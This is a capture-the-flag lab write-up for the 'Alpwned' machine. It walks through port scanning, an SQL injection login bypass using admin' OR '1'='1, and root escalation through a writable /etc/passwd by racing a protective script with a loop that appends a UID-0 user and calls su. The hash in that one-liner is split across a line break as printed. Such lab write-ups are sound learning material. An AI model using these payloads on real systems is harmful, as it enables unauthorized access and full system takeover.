# Alpwned

---

*lab link:* https://hackerdna.com/labs/alpwned/

---

### port Scanning

```bash
rustscan -a 18.201.205.39 -g -- -Pn
sudo nmap -sTCV -Pn -open -T4 -p22,80,2000,5060,7681 18.201.205.39
```

![[Pasted image 20260612180152.png]]

after checking the website on port 80, I always start by adding the host entry into /etc/hosts for lesser webapp errors.

![[Pasted image 20260612180805.png]]
![[Pasted image 20260613003305.png]]

### enumerating paths with Feroxbuster

```bash
feroxbuster --url http://techcorp.local-C 404
```

![[Pasted image 20260612180847.png]]

After seeing the login form, I thought of SQLi. but it seam that it was blocked.

![[Pasted image 20260612181101.png]]

Eventually, some characters are blocked since an invalid SQL query results in an `sqlite3` error, which discloses which SQL engine we're dealing with.

The app should run a query like this:

```sql
SELECT * FROM users WHERE username = '<username>' AND password = '<password>';
```

So, to bypass the comment characters blockage, the resulting query becomes:

```sql
SELECT * FROM users WHERE username = 'admin' OR '1'='1' AND password = '<password>';
```

To pass `'admin' OR '1'='1'` into the username field, we input only `admin' OR '1'='1`, because the application concatenates the input into the string, adding the surrounding quotes. We will be logged only if that user exists in the database.

and it worked! 

SSH credentials are on this page.
![[Pasted image 20260612183420.png]]

### Accessing the machine

after connecting with SSH credentials, we can find our first flag

![[Pasted image 20260612183849.png]]

### PrivEsc

checking the permissions of /etc/passwd, I can see that everyone can wright into in. This is our PE vector.

![[Pasted image 20260613000152.png]]

To do so, we need to add a new user that uses the same bin as root so I create MD5 hash for a password
```bash
openssl passwd w00t
```

![[Pasted image 20260613000356.png]]

so lets do some testing before
![[Pasted image 20260613000546.png]]

Weird the last line isn't what i just added and no errors while adding it.

Maybe it's protected?

![[Pasted image 20260613000722.png]]

It's not.

I remember that some script was running running by root but couldn't read it. maybe something is blocking what we're doing.

![[Pasted image 20260613000949.png]]

I took the same line for root in /etc/passwd, just changed the username and added the hash for my password. 
Still blocked.

![[Pasted image 20260613001259.png]]

So the idea is to try to elevate our session quickly maybe.
This time, we execute a one liner the add the line to /ect/passwd and change the user directly.

```bash
while true; do echo 'root2:$1$itNtQ.2P$/Dmq0fYnhFK3KFzhjWX3
w1:0:0:root:/root:/bin/bash' >> /etc/passwd; su root2; done
```

![[Pasted image 20260613001433.png]]

And it worked! 
we're are root now.

the second flag will be at the usage place

If you're curious (and you should be), go look into that script that was blocking us at first. Cleaver but a race condition exploitation could bypass it.

---

Happy Hunting!

